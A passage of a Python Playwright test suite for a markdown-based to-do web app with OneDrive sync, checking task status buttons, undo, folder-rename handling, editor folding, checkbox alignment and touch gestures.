        check(f"{who}: the kept file is untouched, the other is in .trash", fs.get(keep) == G[keep] and lose not in fs and any(k.startswith(".trash/") and v == G[lose] for k, v in fs.items()), sorted(fs))
        check(f"{who}: one row, no ⚠, the subtask still under it", page.locator(".row-dup").count() == 0 and page.evaluate("() => [__todo.get('t-g').file, __todo.all().filter(t => t.dupOf).length]") == [keep, 0] and "t-sub" in page.evaluate(ids), page.evaluate(ids))
        check(f"{who}: no page errors", not errors, errors[:3]); ctx.close()

    # --- midnight ---
    M = {"a.md": r3_fm("t-a", "Tomorrow's", "remind: [2026-12-24, 2026-12-26]\n"), "b.md": r3_fm("t-b", "Due tomorrow", "due: 2026-12-26\nremind: 2026-12-25\n", order=2)}
    ctx, page, errors, fg = r3_open(browser, M, now="2026-12-25T23:58:00", view="due")
    seq = max(it["seq"] for it in fg.live()); before = page.evaluate(section, "t-b")
    page.evaluate("() => { __shift(5 * 60000); __todo.newDayCheck(); }"); page.wait_for_timeout(300)
    check("midnight: the list redraws with the new day", before.lower().startswith("today") and page.evaluate(section, "t-a").lower().startswith("today") and page.evaluate(dates, "t-b")[-1] == ["due", "12/26", "due-today", True], (before, page.evaluate(section, "t-a"), page.evaluate(dates, "t-b")))
    check("…and writes nothing", max(it["seq"] for it in fg.live()) == seq and fg.files()["a.md"] == M["a.md"])
    check("midnight: no page errors", not errors, errors[:3]); ctx.close()



def test_r35_status(browser):
    print("\n[35] R3-5: the status button, hold = Active, one Done everywhere")
    T = "2026-12-25"
    files = {
        "one.md": r3_fm("t-one", "One-off", "due: 2026-12-26\nremind: [2026-12-25 17:00, 2026-12-26 12:00 due+0@12:00]\nmystery: x\n", "Notes\n"),
        "rec.md": r3_fm("t-rec", "Recycle", "due: 2026-12-25\nremind: 2026-12-25 17:00 due+0@17:00\nrepeat: weekly\n", "- [x] a\n- [ ] b\n", order=2),
        "cop.md": r3_fm("t-cop", "Copied", "due: 2026-12-25\nremind: 2026-12-25 17:00 due+0@17:00\nrepeat: weekly, keep copies\n", order=3),
        "par.md": r3_fm("t-par", "Parent", "remind: 2026-12-25 17:00\n", "- [ ] a line\n", order=4),
        "kid.md": "---\nid: t-kid\ntitle: Kid\nstatus: open\nparent: t-par\norder: 1\n---\n",
        "odd.md": r3_fm("t-odd", "Odd", status="waiting", order=5),
        "arc.md": r3_fm("t-arc", "Old", status="archived", order=6),
        "note.md": r3_fm("t-note", "A bullet", "prefix: bullet\n", order=7)}
    strip = lambda fs: sorted(re.sub(r"\nid: \S+", "\nid: X", v) if "-2027" in k or "-2026" in k else v for k, v in fs.items() if not k.startswith((".", "_")))
    results = {}
    for i, name, extra in (("t-one", "one-off", None), ("t-rec", "Recycle", None), ("t-cop", "Copy", None), ("t-par", "open subtasks, only this", "one"), ("t-par", "open subtasks, check all", "all")):
        for how in ("list", "button", "popup"):
            ctx, page, errors, fg = r3_open(browser, files, phone=(how == "button"))
            page.evaluate("() => { __todo.S.rmdOpen = false; document.querySelector('#modal [data-a=close]')?.click(); }"); page.wait_for_timeout(150)
            if how == "list": page.locator(f'.row[data-id="{i}"] .ck').click()
            elif how == "button": page.evaluate(f"() => __todo.openDrawer('{i}')"); page.wait_for_timeout(250); page.click("#d-status")
            else:
                page.evaluate(f"() => {{ const t = __todo.get('{i}'); __todo.rmdPopup(t, t.remind[0]); }}"); page.click("#modal [data-a=done]")
            page.wait_for_timeout(200)
            if extra: page.click(f"#modal [data-a={extra}]")
            if extra == "all": page.wait_for_timeout(350); page.click("#modal [data-a=all]")
            page.wait_for_timeout(700)
            results.setdefault(name, {})[how] = strip(fg.files())
            closed = not page.evaluate("!!__todo.S.editing"); undo = page.locator("#undo.on").count() == 1
            r3_undo(page)
            check(f"Done from the {how} ({name}): editor closed, Undo restores every file", closed and undo and {k: v for k, v in fg.files().items() if not k.startswith((".", "_"))} == files, {k: v for k, v in fg.files().items() if v != files.get(k)})
            check(f"…no page errors, If-Match everywhere", not errors and not fg.violations, (errors[:2], fg.violations[:2])); ctx.close()
        r = results[name]; check(f"{name}: the same files from the list, the button and the popup", r["list"] == r["button"] == r["popup"] and r["list"] != sorted(files.values()), r["button"])
    txt = "\n".join(results["Recycle"]["button"])
    check("Recycle from the editor really rolls forward (the old dropdown didn't)", "due: 2027-01-01\nremind: 2027-01-01 17:00 due+0@17:00" in txt and "- [x]" not in txt, txt)

    # --- the button itself ---
    for phone in (True, False):
        who = "phone" if phone else "PC"
        ctx, page, errors, fg = r3_open(browser, files, phone=phone); page.evaluate("() => { document.querySelector('#modal [data-a=close]')?.click(); }"); page.wait_for_timeout(150)
        hold = lambda sel: (lambda b: (page.mouse.move(b["x"] + b["width"] / 2, b["y"] + b["height"] / 2), page.mouse.down(), page.wait_for_timeout(650), page.mouse.up(), page.wait_for_timeout(500)))(page.locator(sel).first.bounding_box())
        page.evaluate("() => __todo.openDrawer('t-one')"); page.wait_for_timeout(300)
        look = lambda: page.evaluate("() => { const b = document.querySelector('#d-status'); return [b.innerText.trim(), !!b.querySelector('.sts-dot')]; }")
        box = page.evaluate("() => { const r = document.querySelector('#d-stsbar').getBoundingClientRect(); return [r.bottom, innerHeight, r.height]; }")
        check(f"{who}: open = an empty box, no text; the bar is pinned to the bottom and slim", look() == ["", False] and abs(box[0] - box[1]) <= 1 and box[2] <= 60, (look(), box))
        page.screenshot(path=str(SHOTS / f"55-{'phone' if phone else 'pc'}-r35-editor.png"))
        page.evaluate("() => { document.querySelector('.app-expand')?.click(); }"); page.wait_for_timeout(150)
        check(f"{who}: visible in full-screen notes", page.evaluate("document.querySelector('#drawer').classList.contains('notes-big')") and page.is_visible("#d-status"))
        page.evaluate("() => { document.querySelector('.app-expand')?.click(); }")
        hold("#d-status")
        check(f"{who}: hold = Active (unsaved, the editor stays)", look() == ["Active", True] and page.evaluate("!!__todo.S.editing") and fg.files()["one.md"] == files["one.md"] and page.is_enabled("#d-save"), look())
        page.fill("#f-title", "One-off, edited"); page.click("#d-save"); page.wait_for_timeout(400)
        check(f"{who}: …saved with the other edits", "title: One-off, edited\nstatus: active\n" in fg.files()["one.md"], fg.files()["one.md"])
        page.evaluate("document.querySelector('#d-more').scrollIntoView({block: 'end'})")
        check(f"{who}: with the fields unfolded, the footer can be scrolled clear of the pinned bar", page.evaluate("document.querySelector('#d-more').getBoundingClientRect().bottom <= document.querySelector('#d-stsbar').getBoundingClientRect().top"))
        page.click("#d-more"); page.locator("#pop button", has_text="Not active any more").click(); check(f"{who}: ⋯ has it too", look() == ["", False])
        page.fill("#f-title", "Edited again"); page.click("#d-status"); page.wait_for_timeout(700)
        check(f"{who}: tap with unsaved edits: they are saved, then done", "title: Edited again\nstatus: done\n" in fg.files()["one.md"] and "completed: 2026-12-25" in fg.files()["one.md"] and "mystery: x" in fg.files()["one.md"] and not page.evaluate("!!__todo.S.editing"), fg.files()["one.md"])
        r3_undo(page); check(f"{who}: Undo reopens it, the edit stays", "title: Edited again\nstatus: open\n" in fg.files()["one.md"], fg.files()["one.md"])
        # reopen
        page.evaluate("() => { __todo.S.showArchived = true; __todo.openDrawer('t-arc'); }"); page.wait_for_timeout(300)
        was = look(); page.click("#d-status"); page.wait_for_timeout(500)
        check(f"{who}: a tap on an archived task reopens it, the editor stays", was[0] == "Archived" and look() == ["", False] and page.evaluate("__todo.S.editing") == "t-arc" and "status: open" in fg.files()["arc.md"])
        page.evaluate("() => __todo.openDrawer('t-odd')"); page.wait_for_timeout(300)
        was = look(); page.click("#d-status"); page.wait_for_timeout(150)
        check(f"{who}: an unknown status shows ⚠ and a tap asks", "waiting" in was[0] and page.locator("#modal [data-a=active]").count() == 1); page.click("#modal [data-a=active]")
        check(f"{who}: …and the choice waits for Save", look() == ["Active", True] and fg.files()["odd.md"] == files["odd.md"]); page.click("#d-saveclose"); page.wait_for_timeout(400)
        check(f"{who}: …saved", "status: active" in fg.files()["odd.md"])
        # cancelled and failing
        page.evaluate("() => __todo.openDrawer('t-par')"); page.wait_for_timeout(300); page.fill("#f-title", "Parent, edited"); page.click("#d-status"); page.wait_for_selector("#modal [data-a=cancel]"); page.click("#modal [data-a=cancel]"); page.wait_for_timeout(300)
        check(f"{who}: Cancel in the dialog: edits saved, the editor stays, not done", page.evaluate("__todo.S.editing") == "t-par" and "title: Parent, edited\nstatus: open" in fg.files()["par.md"])
        page.click("#d-status"); page.wait_for_selector("#modal [data-a=cancel]"); page.keyboard.press("Escape"); page.wait_for_timeout(200); page.click("#d-status"); page.wait_for_timeout(200)
        check(f"{who}: …also after Escape the button still works", page.locator("#modal [data-a=one]").count() == 1); page.click("#modal [data-a=cancel]")
        fg.ext_edit("par.md", fg.files()["par.md"].replace("Parent, edited", "Changed elsewhere"))
        page.fill("#f-title", "Mine"); page.click("#d-status"); page.wait_for_selector("#modal .cf-btns"); page.click("#modal [data-a=both]"); page.wait_for_timeout(900)
        check(f"{who}: a conflict while saving: nothing is marked done, the editor stays", page.evaluate("__todo.S.editing") == "t-par" and "status: open" in fg.files()["par.md"] and "Changed elsewhere" in fg.files()["par.md"], fg.files()["par.md"])
        page.evaluate("() => __todo.closeDrawer(true)"); page.wait_for_timeout(200)
        # the list: hold
        hold('.row[data-id="t-rec"] .ck')
        check(f"{who}: list: hold the checkbox = Active, one line changes, not done", fg.files()["rec.md"] == files["rec.md"].replace("status: open", "status: active") and page.locator('.row[data-id="t-rec"] .ck .dot').count() == 1, fg.files()["rec.md"])
        r3_undo(page); check(f"{who}: …Undo", fg.files()["rec.md"] == files["rec.md"])
        hold('.row[data-id="t-rec"] .ck'); hold('.row[data-id="t-rec"] .ck'); check(f"{who}: …and off again", fg.files()["rec.md"] == files["rec.md"])
        check(f"{who}: a bullet takes no taps", page.locator('.row[data-id="t-note"] .pfx button').count() == 0)
        page.evaluate("() => { document.documentElement.style.setProperty('--z', '1.75'); __todo.openDrawer('t-one'); }"); page.wait_for_timeout(500); page.fill("#f-title", "Long " * 60)
        bar = page.evaluate("() => { const r = document.querySelector('#d-stsbar').getBoundingClientRect(), b = document.querySelector('#d-status').getBoundingClientRect(); return [r.right <= innerWidth + 1, r.height, b.right <= innerWidth, Math.abs(r.bottom - innerHeight) <= 1, r.left, r.right, innerWidth, document.querySelector('#drawer').getBoundingClientRect().right, document.querySelector('#drawer').scrollWidth]; }")
        page.screenshot(path=str(SHOTS / f"56-{'phone' if phone else 'pc'}-r35-large.png"))
        check(f"{who}: long title and 175 % text: the bar still fits", bar[0] and bar[1] <= 80 and bar[2] and bar[3], bar)
        check(f"{who}: no page errors, If-Match on every write", not errors and not fg.violations, (errors[:3], fg.violations[:2])); ctx.close()
    # the keyboard hides the bar; a new task; an old draft
    ctx, page, errors, fg = r3_open(browser, files, phone=True); page.evaluate("() => { document.querySelector('#modal [data-a=close]')?.click(); }")
    page.evaluate("() => __todo.openDrawer('t-one')"); page.wait_for_timeout(200); page.focus("#f-title")
    vp = page.viewport_size; page.set_viewport_size({"width": vp["width"], "height": vp["height"] // 2}); page.wait_for_timeout(200)
    check("phone: hidden while the keyboard is up", not page.is_visible("#d-status")); page.set_viewport_size(vp); page.wait_for_timeout(200)
    check("…and back afterwards", page.is_visible("#d-status")); page.evaluate("() => __todo.closeDrawer(true)")
    n = len(fg.files()); page.evaluate("() => __todo.newTask({ list:'' })") if page.evaluate("!!__todo.newTask") else page.evaluate("() => { const t = { file:'', version:null, id:'t-new', title:'', status:'open', prefix:'', list:'', collections:[], parent:'', order:9, due:'', repeat:'', series:'', completed:'', demoted_into:'', body:'', extra:{}, unknown:[], isNew:true }; __todo.S.tasks.set(t.id, t); __todo.openDrawer(t.id); }")
    page.wait_for_timeout(200); page.click("#d-status"); page.wait_for_timeout(200)
    check("a new task without a title: asks for one, saves nothing", len(fg.files()) == n and "title" in page.inner_text("#toast"))
    page.fill("#f-title", "Brand new"); page.click("#d-status"); page.wait_for_timeout(600)
    check("a new task: saved and done in one tap", "status: done" in fg.files().get("brand-new.md", ""), sorted(fg.files()))
    check("no page errors", not errors, errors[:3]); ctx.close()



def test_r38_folder_id(browser):
    print("\n[38] R3-8: the task folder is remembered by its id")
    F = {"one.md": r3_fm("t-1", "One"), "Home/two.md": r3_fm("t-2", "Two"), "_todo.json": '{\n  "format": 6,\n  "folders": ["Home"]\n}\n'}
    init = TEST_AUTH + "if (!localStorage.getItem('todo.everSignedIn')){" + ls_init(**{"todo.source": "onedrive", "todo.folder": FOLDER, "todo.pollMs": 60000, "todo.everSignedIn": True, "todo.list": ""}) + "}"
    ready = "__todo.S.store && __todo.S.store.ready === true && !__todo.S.firstFill"
    def start(fg, wait=True):
        ctx, page, errors = new_page(browser, init=init); fg.install(page); page.goto(APP)
        if wait: page.wait_for_function(ready); page.wait_for_timeout(200)
        return ctx, page, errors
    def restart(page): page.reload(); page.wait_for_function(ready); page.wait_for_timeout(300)
    def add(page, title): page.fill("#qa", title); page.press("#qa", "Enter"); page.wait_for_timeout(500)
    def drop(page, title): row(page, title).locator(".row-more").click(); page.locator("#pop button", has_text="Delete").click(); page.click("#modal [data-a=ok]"); page.wait_for_timeout(600)
    poll = lambda page: (page.evaluate("() => __todo.poll(true)"), page.wait_for_timeout(300))
    ls_get = lambda page, k: page.evaluate("k => JSON.parse(localStorage.getItem(k) || 'null')", k)

    fg = FakeGraph(FOLDER, F, raw=True)
    a, pa, ea = start(fg); b, pb, eb = start(fg)
    check("a fresh device finds the folder by name, then uses only its id", not fg.by_path_calls and ls_get(pa, "todo.folderId") == {"user": "test@example.com", "folder": FOLDER, "id": "ROOTFOLDER"} or not fg.by_path_calls and ls_get(pa, "todo.folderId")["id"] == "ROOTFOLDER", (fg.by_path_calls[:4], ls_get(pa, "todo.folderId")))
    fg.ext_rename_root("HTA New")
    add(pa, "Before the check")                                  # this device hasn't noticed the rename yet
    check("renamed elsewhere, not noticed yet: a new task still lands in the folder", "before-the-check.md" in fg.files() and not fg.stray, (sorted(fg.files()), fg.stray))
    drop(pb, "One")
    check("…and a deleted one in its .trash", "one.md" not in fg.top_files() and len([k for k in fg.trash() if k.endswith(".md")]) == 1 and not fg.stray, sorted(fg.files()))
    for page, who in ((pa, "A"), (pb, "B")):
        n = fg.downloads(); poll(page)
        check(f"device {who}: the next check notices the new name, once", ls_get(page, "todo.folder") == "HTA New" and "now called “HTA New”" in page.inner_text("#toast") and page.evaluate("__todo.S.store.name").endswith("HTA New"), (ls_get(page, "todo.folder"), page.inner_text("#toast")))
    pa.wait_for_timeout(100); logs = pa.evaluate("(localStorage.getItem('todo.deviceLog') || '').split('is now').length - 1"); poll(pa)
    check("…no second note", pa.evaluate("(localStorage.getItem('todo.deviceLog') || '').split('is now').length - 1") == logs == 1, logs)
    n = fg.downloads(); restart(pa)
    check("restart after the rename: from the device copy, nothing downloaded again", fg.downloads() == n and row(pa, "Two").count() + pa.evaluate("__todo.all().length") >= 2, fg.downloads() - n)
    fg.ext_rename_root("Work stuff/Tasks/HTA New"); restart(pb)
    check("moved into another folder, noticed at the start", ls_get(pb, "todo.folder") == "Work stuff/Tasks/HTA New" and "moved" in pb.inner_text("#toast"), (ls_get(pb, "todo.folder"), pb.inner_text("#toast")))
    add(pb, "After the move"); check("…adding works", "after-the-move.md" in fg.files())
    pb.evaluate("async () => { await __todo.S.store.src.createFolder('Later'); }")
    pb.evaluate("async () => { const t = __todo.all().find(x => x.title === 'After the move'); t.list = 'Later'; await __todo.saveTask(t); await __todo.S.store.create('Later/x.md', '---\\nid: t-x\\ntitle: X\\nstatus: open\\norder: 1\\n---\\n'); }"); pb.wait_for_timeout(300)
    check("…subfolders too (make, move into, create in)", "Later/after-the-move.md" in fg.files() and "Later/x.md" in fg.files(), sorted(fg.files()))
    fg.expire_before = 10**9; poll(pa); pa.wait_for_timeout(400); fg.expire_before = 0
    check("an expired change feed: the folder is still found by id", "After the move" in pa.evaluate("__todo.all().map(t => t.title)") and not fg.by_path_calls, fg.by_path_calls[:4])
    check("no stray folder, no create by path, no page errors", not fg.stray and not fg.violations and not ea and not eb, (fg.stray, fg.violations, ea, eb))

    # --- deleted, then another with the same name ---
    n = len(fg.files()); fg.ext_delete_root(); poll(pa)
    check("deleted while open: a clear message, the list stays", "was deleted" in pa.inner_text("#toast") and pa.evaluate("__todo.all().length") > 0, pa.inner_text("#toast"))
    add(pa, "Nowhere to go")
    check("…a new task isn't saved and nothing is created", not fg.stray and len(fg.files()) == n and "was deleted" in pa.inner_text("#toast") and pa.input_value("#qa") == "Nowhere to go", (fg.stray, pa.inner_text("#toast")))
    pb.reload(); pb.wait_for_selector(".start", timeout=8000)
    check("…a start says so too, without asking anything", "was deleted" in pb.inner_text(".start") and pb.locator("#modal-bg.on").count() == 0, pb.inner_text(".start"))
    fg.ext_new_root({"other.md": r3_fm("t-o", "From the other folder"), "_todo.json": F["_todo.json"]})
    pb.reload(); pb.wait_for_selector("#modal [data-a=ok]", timeout=8000)
    check("deleted and made again with the same name: the app asks", "isn't the same one" in pb.inner_text("#modal")); pb.click("#modal [data-a=cancel]"); pb.wait_for_timeout(200)
    check("…Not now: nothing opened or created", pb.locator(".start").count() == 1 and len(fg.files()) == 2)
    pb.reload(); pb.wait_for_selector("#modal [data-a=ok]", timeout=8000); pb.click("#modal [data-a=ok]"); pb.wait_for_function(ready); pb.wait_for_timeout(300)
    check("…Use the other folder: its tasks, none of the old ones", pb.evaluate("__todo.all().map(t => t.title)") == ["From the other folder"] and ls_get(pb, "todo.folderId")["id"] == "ROOT2", pb.evaluate("__todo.all().map(t => t.title)"))
    check("no stray files, no page errors", not fg.stray and not ea and not eb, (fg.stray, ea[:2], eb[:2])); a.close(); b.close()

    # --- the first start after the update: copy, drafts and shown reminders move from the name to the id ---
    fg = FakeGraph(FOLDER, F, raw=True); a, pa, ea = start(fg)
    pa.evaluate("""async f => { const s = __todo.S.store.scope, old = 'onedrive|' + s.split('|')[1] + '|' + f.toLowerCase(); await __todo.S.store.save([], [], __todo.S.store.token);
        await __todo.devCache.renameScope(s, old); localStorage.removeItem('todo.folderId'); localStorage.removeItem('todo.scopeIds');
        localStorage.setItem('todo.autodraft|' + old + '|t-1', JSON.stringify({ probe:1 })); localStorage.setItem('todo.remindSeen', JSON.stringify({ [old + '|t-1|2099-01-01 08:00']: { at: Date.now() } })); __todo.S.store.usable = false; }""", FOLDER)
    n = fg.downloads(); restart(pa)
    keys = pa.evaluate("Object.keys(localStorage).filter(k => k.startsWith('todo.autodraft|')).concat(Object.keys(JSON.parse(localStorage.getItem('todo.remindSeen') || '{}')))")
    check("update from an older build: the device copy is kept, nothing downloaded again", fg.downloads() == n and pa.evaluate("__todo.S.store.stats.warm") == 3, (fg.downloads() - n, pa.evaluate("__todo.S.store.info()")))
    check("…drafts and shown reminders move along", all("|id:ROOTFOLDER|" in k for k in keys) and len([k for k in keys if "autodraft" not in k]) <= 1, keys)
    check("…no page errors", not ea, ea[:2]); a.close()

    # --- work OneDrive: no change feed ---
    fg = FakeGraph(FOLDER, F, raw=True); fg.no_delta = True; a, pa, ea = start(fg)
    fg.ext_rename_root("Renamed"); poll(pa); add(pa, "Without a feed")
    check("listing fallback: a rename breaks nothing", "without-a-feed.md" in fg.files() and not fg.stray and not fg.by_path_calls, (sorted(fg.files()), fg.by_path_calls[:3]))
    pa.evaluate("() => { __todo.S.store.src._rootAt = 1; }"); poll(pa)
    check("…and the new name is noticed within minutes", ls_get(pa, "todo.folder") == "Renamed", ls_get(pa, "todo.folder"))
    check("…no page errors, no violations", not ea and not fg.violations, (ea[:2], fg.violations)); a.close()

    # --- a wrong name in Settings ---
    fg = FakeGraph("Something else", F, raw=True); a, pa, ea = start(fg, wait=False); pa.wait_for_selector(".start", timeout=8000)
    check("a folder name that doesn't exist: not found, nothing created", "wasn't found" in pa.inner_text(".start") and not fg.stray and len(fg.files()) == 3, pa.inner_text(".start")); a.close()



def test_r39_editor(browser):
    print("\n[39] R3-9, R3-10: folded fields, notes font, checkbox alignment, list buttons back to plain text")
    files = {"a.md": r3_fm("t-a", "Everything", "collections: [errands]\ndue: 2027-01-05\nremind: [2026-12-28 09:00, 2027-01-04]\nrepeat: weekly\nmystery: 1\n", "Notes\n"),
             "bad.md": r3_fm("t-bad", "Broken", "due: someday\nremind: whenever\nrepeat: sometimes\n", order=2), "p.md": r3_fm("t-p", "Plain", order=3), "s.md": r3_fm("t-s", "Child", "parent: t-p\n", order=4)}
    for phone in (True, False):
        who = "phone" if phone else "PC"
        ctx, page, errors, fg = r3_open(browser, files, phone=phone, fields=False)
        opn = lambda i: (page.evaluate(f"() => __todo.openDrawer('{i}')"), page.wait_for_timeout(400))
        vis = lambda: [x for x in ("#f-title", "#d-sum", "#f-due", "#f-list", "#f-coll", "#f-rep", "#rmd-picks", "#f-prefix") if page.is_visible(x)]
        h = lambda: page.evaluate("document.querySelector('#editor-wrap').getBoundingClientRect().height")
        opn("t-a"); s = page.inner_text("#d-sum")
        check(f"{who}: opens folded: the title and one summary line", vis() == ["#f-title", "#d-sum"] and all(x in s for x in ("Dec 28 +1", "Jan 5, 2027", "↻ weekly", "errands")), (vis(), s))
        check(f"{who}: the unknown-key warning still shows", "mystery" in page.inner_text("#d-unknown") and page.is_visible("#d-unknown"))
        folded = h(); page.screenshot(path=str(SHOTS / f"57-{'phone' if phone else 'pc'}-r39-folded.png"))
        page.click("#d-sum"); check(f"{who}: a tap unfolds everything, nothing changed", len(vis()) == 8 and not page.is_enabled("#d-save") and folded >= h(), (vis(), folded, h()))
        page.fill("#f-coll", "errands, 2"); page.click("#d-sum"); page.wait_for_timeout(100)
        check(f"{who}: folding keeps the edit and shows it", "errands, 2" in page.inner_text("#d-sum") and page.is_enabled("#d-save") and vis() == ["#f-title", "#d-sum"], page.inner_text("#d-sum"))
        page.click("#d-save"); page.wait_for_timeout(500)
        check(f"{who}: saving while folded writes only that", "collections: [errands, 2]" in fg.files()["a.md"].replace("'", "").replace('"', "") and "repeat: weekly" in fg.files()["a.md"] and "[2026-12-28 09:00, 2027-01-04]" in fg.files()["a.md"], fg.files()["a.md"])
        page.click("#d-sum"); page.evaluate("() => __todo.closeDrawer(true)"); opn("t-a")
        check(f"{who}: folded again the next time it opens", vis() == ["#f-title", "#d-sum"])
        page.evaluate("() => __todo.S.editor.isMarkdownMode() || 0"); opn("t-bad"); s = page.inner_text("#d-sum")
        check(f"{who}: unreadable values show ⚠ in the summary, and in the warning line", s.count("⚠") >= 2 and "someday" in s and "↻ sometimes" in s, s)
        page.click("#d-sum"); check(f"{who}: …and can be reached", page.is_visible("#f-due") and page.is_visible(".rmd-bad-val"))
        page.evaluate("() => { __todo.get('t-bad').diskChanged = true; document.querySelector('#d-banner').classList.add('on'); document.querySelector('#d-sum').click(); }")
        check(f"{who}: the 'changed elsewhere' banner shows while folded", page.is_visible("#d-banner")); page.evaluate("() => __todo.closeDrawer(true)")
        opn("t-s"); check(f"{who}: a subtask's summary names its parent", "↳ Plain" in page.inner_text("#d-sum"), page.inner_text("#d-sum"))
        # R3-10: font and alignment at several text sizes
        for z in (0.85, 1, 1.25, 1.75):
            page.evaluate("z => document.documentElement.style.setProperty('--z', z)", z)
            page.evaluate("() => { __todo.S.editor.changeMode('wysiwyg', true); __todo.S.editor.setMarkdown('- [ ] first\\n- [x] second\\n\\n* dot', false); }"); page.wait_for_timeout(80)
            m = page.evaluate("""() => { const c = document.querySelector('#editor .toastui-editor-ww-container .toastui-editor-contents'); const li = c.querySelector('.task-list-item'), p = li.querySelector('p'), b = getComputedStyle(li, '::before'), r = li.getBoundingClientRect(), t = document.createRange(); t.selectNodeContents(p); const x = t.getBoundingClientRect();
                const row = document.querySelector('.row .ttl'); return { notes: parseFloat(getComputedStyle(p).fontSize), list: parseFloat(getComputedStyle(row).fontSize), box: r.top + parseFloat(b.top) + parseFloat(b.height) / 2, text: x.top + x.height / 2, right: r.left + parseFloat(b.width), left: x.left }; }""")
            check(f"{who}, text {z}: notes as large as the list's titles, the box level with its text and beside it", abs(m["notes"] - m["list"]) < 0.1 and abs(m["box"] - m["text"]) <= 1 and m["left"] >= m["right"] + 2, m)
        page.screenshot(path=str(SHOTS / f"58-{'phone' if phone else 'pc'}-r310-notes.png"))
        page.evaluate("() => { document.documentElement.style.setProperty('--z', '1'); }")
        box = page.locator("#editor .toastui-editor-ww-container .task-list-item").first.bounding_box(); page.mouse.click(box["x"] + 9, box["y"] + 12); page.wait_for_timeout(100)
        check(f"{who}: tapping the box still ticks it", "[x] first" in page.evaluate("__todo.S.editor.getMarkdown()"), page.evaluate("__todo.S.editor.getMarkdown()"))
        # R3-10: the list buttons
        flat = lambda x: re.sub(r"\n\s*\n+", "\n", x.replace("* ", "- ")).strip()
        for mode in ("wysiwyg", "markdown"):
            page.evaluate("m => __todo.S.editor.changeMode(m, true)", mode)
            for md, btn, want in (("- [ ] aaa\n- [ ] bbb\n- [x] ccc", "task", "- [ ] aaa\nbbb\n- [x] ccc"), ("- aaa\n- bbb\n- ccc", "bullet", "- aaa\nbbb\n- ccc"),
                                  ("- [ ] aaa\n    - [x] bbb", "task", "- [ ] aaa\nbbb"), ("- [ ] aaa\n    - [ ] bbb\n        - [ ] ddd\n    - [ ] eee", "task", "- [ ] aaa\nbbb\n- [ ] ddd\n- [ ] eee"), ("- aaa\n- bbb", "task", "- aaa\n- [ ] bbb"), ("- [ ] bbb", "task", "bbb"), ("bbb", "bullet", "- bbb"), ("bbb", "task", "- [ ] bbb")):
                page.evaluate("m => __todo.S.editor.setMarkdown(m, false)", md); page.wait_for_timeout(60)
                page.locator("#editor .ProseMirror:visible").get_by_text("bbb").last.click(); page.wait_for_timeout(80)
                page.locator(f"#editor .toastui-editor-toolbar-icons.{btn}-list").click(); page.wait_for_timeout(80)
                got = page.evaluate("__todo.S.editor.getMarkdown()")
                check(f"{who}, {mode}: {btn} button on bbb in {md!r}", flat(got) == flat(want), got)
        page.evaluate("() => __todo.closeDrawer(true)")
        page.evaluate("() => { __todo.S.editor.changeMode('wysiwyg', true); }")
        check(f"{who}: no page errors, nothing else written", not errors and fg.files()["p.md"] == files["p.md"] and fg.files()["bad.md"] == files["bad.md"], errors[:3]); ctx.close()



def test_r311_gestures(browser):
    print("\n[311] R3-11: no gesture gets stuck: rows redrawn or removed under the finger, app switches, lost touches")
    files = {f"t{i}.md": r3_fm(f"t-{i}", f"Task {i}", "due: 2026-12-30\ncollections: ['5']\n", order=i) for i in range(1, 9)}
    ctx, page, errors, fg = r3_open(browser, files, phone=True)
    page.evaluate("() => { __todo.S.view = 'list'; __todo.S.list = ''; __todo.render(); }"); page.wait_for_timeout(200)
    cdp = ctx.new_cdp_session(page)
    ev = lambda kind, x=0, y=0: cdp.send("Input.dispatchTouchEvent", {"type": kind, "touchPoints": [] if kind in ("touchEnd", "touchCancel") else [{"x": x, "y": y}]})
    mid = lambda sel: page.evaluate("s => { const r = document.querySelector(s).getBoundingClientRect(); return [r.left + r.width / 2, r.top + r.height / 2]; }", sel)
    row_sel = lambda i, sub: f'.row[data-id="t-{i}"] {sub}'
    state = lambda: page.evaluate("() => ({ dragging: !!__todo.S.dragging, moving: !!__todo.S.moving, gesture: !!__todo.S.gesture, g: !!window.__lvGesture(), ph: document.querySelectorAll('.drag-ph').length, cls: document.querySelector('#rows').classList.contains('dragging'), bubble: !document.querySelector('#lv-bubble').hidden, hint: !!document.querySelector('.on.drag-hint, #drag-hint.on') })")
    log = lambda: page.evaluate("localStorage.getItem('todo.deviceLog') || ''")
    def works(what):
        """the list redraws, a tap opens, the date slides: nothing left over"""
        page.wait_for_timeout(450); st = state()
        page.evaluate("() => { __todo.get('t-8').title = 'Redrawn'; __todo.render(); }"); drawn = "Redrawn" in page.inner_text("#rows")
        page.evaluate("() => { __todo.get('t-8').title = 'Task 8'; __todo.render(); }")
        due0 = page.evaluate("__todo.get('t-5').due"); x, y = mid(row_sel(5, "[data-g=date]"))
        ev("touchStart", x, y); page.wait_for_timeout(560); ev("touchMove", x, y - 30); ev("touchMove", x, y - 32); ev("touchEnd"); page.wait_for_timeout(450)
        slid = page.evaluate("__todo.get('t-5').due") != due0
        x, y = mid(row_sel(5, ".ttl")); page.touchscreen.tap(x, y); page.wait_for_timeout(350); opened = page.evaluate("__todo.S.editing") == "t-5"
        page.evaluate("() => { __todo.closeDrawer(true); }"); page.wait_for_timeout(200)
        check(what, not any(st.values()) and drawn and slid and opened, (st, dict(drawn=drawn, slid=slid, opened=opened)))
    redraw = "() => { __todo.S.n = (__todo.S.n || 0) + 1; __todo.get('t-8').title = 'Redraw ' + __todo.S.n; __todo.render(); }"
    def fresh():
        page.reload(); page.wait_for_function("__todo.S.store && __todo.S.store.ready === true && !__todo.S.firstFill"); page.evaluate("() => { __todo.S.view = 'list'; __todo.S.list = ''; __todo.render(); }"); page.wait_for_timeout(200)

    x, y = mid(row_sel(2, ".ttl")); ev("touchStart", x, y); page.wait_for_timeout(120); page.evaluate(redraw); page.wait_for_timeout(700); ev("touchEnd")
    works("the list is redrawn between the touch and the long press, then the finger lifts"); fresh()
    x, y = mid(row_sel(2, ".ttl")); ev("touchStart", x, y); page.wait_for_timeout(120); page.evaluate("() => { __todo.S.tasks.delete('t-2'); __todo.render(); }"); page.wait_for_timeout(700); ev("touchEnd")
    works("the row disappears before the long press"); fresh()
    x, y = mid(row_sel(2, ".ttl")); ev("touchStart", x, y); page.wait_for_timeout(750); check("a long press lifts the task", state()["dragging"])
    page.evaluate("() => { document.querySelector('.row[data-id=\"t-2\"]').remove(); }"); ev("touchMove", x, y + 70); ev("touchEnd")
    works("the row is removed during a drag"); fresh()
    x, y = mid(row_sel(3, "[data-g=date]")); ev("touchStart", x, y); page.wait_for_timeout(120); page.evaluate(redraw); page.wait_for_timeout(500); ev("touchMove", x, y - 40); ev("touchEnd")
